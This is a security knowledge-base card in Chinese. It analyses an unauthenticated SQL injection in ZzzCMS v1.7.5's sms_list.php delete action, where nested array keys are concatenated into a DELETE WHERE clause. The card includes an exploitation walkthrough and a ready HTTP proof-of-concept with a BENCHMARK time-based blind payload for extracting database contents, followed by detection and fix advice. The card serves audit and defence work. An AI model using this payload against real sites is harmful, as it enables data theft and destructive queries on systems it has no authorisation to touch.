---
id: web-php-sqli-zzzcms-sms-list-db-delete-nested-array-key
title: ZzzCMS v1.7.5 前台 SQL 注入：sms_list.php 的 id 传成嵌套数组，db_cond_to_sqladd 把内层键名原样拼进 DELETE 的 WHERE 条件
type: scenario
domain: web
path: web/generic/sqli
technique: zzzcms-sms-list-db-cond-nested-array-key-sqli
tags:
- sqli
- php
- mysql
- zzzcms
- code-audit
- key-injection
- blind-sqli
- delete-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1203
  verified_at: '2026-12-14T01:58:35+08:00'
  notes: 已对照原文与图06-09核对：sms_list.php act=del 下 id=getform post 传入 db_delete，db_delete 对内层键非0的数组原样进入 db_cond_to_sqladd，后者 else 分支把内层键 $k1 原样拼接；已修正卡片 PoC 与原图不符处（payload 去掉多余#，拼接SQL补回左括号与引号、去掉substr前的AND），修正后与图09响应一致；BENCHMARK时间盲注成立。未执行PoC。
url: /docs/web/generic/sqli/web-php-sqli-zzzcms-sms-list-db-delete-nested-array-key/
draft: false
kb_aliases:
- zzzcms SQL注入
- sms_list.php id 数组注入
- db_cond_to_sqladd 键名注入
- db_delete 数组键注入
- BENCHMARK 时间盲注
---

## 一句话结论

ZzzCMS v1.7.5 前台的 `/plugins/sms/sms_list.php?act=del` 把 POST 的 `id` 原样传入 `db_delete('sms', array('id'=>$id))`；当 `id` 是「不含 0 键」的数组时，`db_delete` 不做任何改写，`db_cond_to_sqladd` 进入嵌套数组分支并把内层键名 `$k1` 直接拼进 `DELETE ... WHERE` 条件，形成无需任何过滤绕过的 SQL 注入，可用 `BENCHMARK` 做时间盲注。

## 原理

- **入口**：`plugins/sms/sms_list.php` 中 `$id = getform("id","post");`，`case 'del'` 执行 `db_delete('sms', array('id'=>$id));`——`$id` 完全来自 POST。
- **db_delete 的数组分支**：`if (ifnum($where)) {...} elseif (is_array($where)) { $arrkey = array_keys($where); if ($arrkey[0] === 0) { $where = array(table_id($table) => $where); } }`。传入 `array('id'=>$id)` 时 `array_keys()[0]` 是 `'id'` 而非 `0`，数组保持原样；最终 `db_cond_to_sqladd($where)` 后拼接成 `DELETE FROM [dbpre]sms <whereadd>`。
- **db_cond_to_sqladd 的嵌套数组分支**：`foreach ($where as $k => $v)`，当 `$v` 是数组且 `isset($v[0])` 不成立（内层键不是 0）时进入 `foreach ($v as $k1 => $v1) { ... else { $s .= "`$k`$k1 " . ($v1) . " AND "; } }`——`$k1`（内层键名）被原样拼进 SQL 条件，`$v1` 是值。
- **注入构造**：POST `id[<key>]=<value>` 即让 `$k1` 等于 `<key>`。把 key 设为 `=(benchmark(...))#`，拼出的条件为 `` `id`=(benchmark(...))# '1' ``，`#` 注释掉后续值，形成完整表达式；由于 key 不经过任何过滤函数，无需考虑 WAF/过滤。
- **验证**：作者在 `db_cond_to_sqladd` 加 SQL 回显后，请求 `id[%3d(benchmark(20000000*(if(0,1,0)),hex(233333)))%23]=1`，响应返回 `DELETE FROM sms  WHERE `id`=(benchmark(20000000*(if(0,1,0)),hex(233333)))# '1'`，确认注入成立，并可用 BENCHMARK 时间盲注取库名等信息。
- **为什么是"前台"**：入口在插件目录，未经过后台登录校验（文件引入的是框架引导而非鉴权逻辑），未认证即可访问。

## 触发条件

- 目标为 ZzzCMS PHP 版 v1.7.5（`plugins/sms/sms_list.php` 可访问、未修复）。
- POST 的 `id` 可传数组（PHP 默认解析 `id[x]=y`），且内层键不含 `0`。
- 数据库为 MySQL（BENCHMARK/注释语法可用），`db_cond_to_sqladd` 为对应版本实现。

## 利用步骤

1. 访问 `/plugins/sms/sms_list.php?act=del`，确认接口存在且无需登录。
2. 先用回显/布尔差异确认注入：`id[=1#]=1` 观察 SQL 结构变化（若环境无回显则直接时间盲注）。
3. 时间盲注 PoC：POST `id[%3d(benchmark(20000000*(if(0,1,0)),hex(233333)))%23]=1`；条件为真时响应延迟（BENCHMARK 执行），为假时立即返回。
4. 按布尔位逐位取库名/表名/字段值（替换 `if()` 条件与 BENCHMARK 次数调整延迟）。
5. 修复：更新 ZzzCMS；`db_cond_to_sqladd` 对内层键名做白名单/转义，`getform` 对 id 强制标量。

## PoC

```http
POST /plugins/sms/sms_list.php?act=del HTTP/1.1
Content-Type: application/x-www-form-urlencoded

id[%3d(benchmark(20000000*(if(0,1,0)),hex(233333)))%23]=1
```

拼接结果（作者加回显后）：

```sql
DELETE FROM sms  WHERE `id`=(benchmark(20000000*(if(0,1,0)),hex(233333)))# '1'
```

## 变体与关联

- 同族「数组键未转义」通用手法：`web-generic-sqli-php-arr2sql-array-key-update-injection`（arr2sql 只转义值不转义键，键名进入 UPDATE 的 SET 表达式）；本卡是 `db_cond_to_sqladd` 的嵌套数组键进入 DELETE 的 WHERE 条件，函数与拼接位置不同。
- 同 CMS 其他漏洞：`web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass`、`web-php-rce-zzzcms-search-keys-array-map-template-probe`（search keys 模板注入 RCE）。
- 变体：`$k1` 除 `#` 注释外也可用 `-- `、`/*` 等注释/闭合；内层数组键可配合 `LIKE`/`FIND`/`BETWEEN` 等分支构造不同语法。
- 边界：目标版本已修复嵌套数组键处理、`id` 被强制转标量、或数据库非 MySQL 时失效。

## 检测与防御

- 检测：请求体出现 `id[...]=` 形式的嵌套数组且键名含 SQL 关键字/函数/注释符；`DELETE FROM` 语句中出现 BENCHMARK/SLEEP/IF 等特征。
- 防御：`db_cond_to_sqladd` 对键名做严格白名单（列名枚举）与转义，值统一参数化；入口对 `id` 做 `intval`/标量校验；升级 ZzzCMS 修复版本。
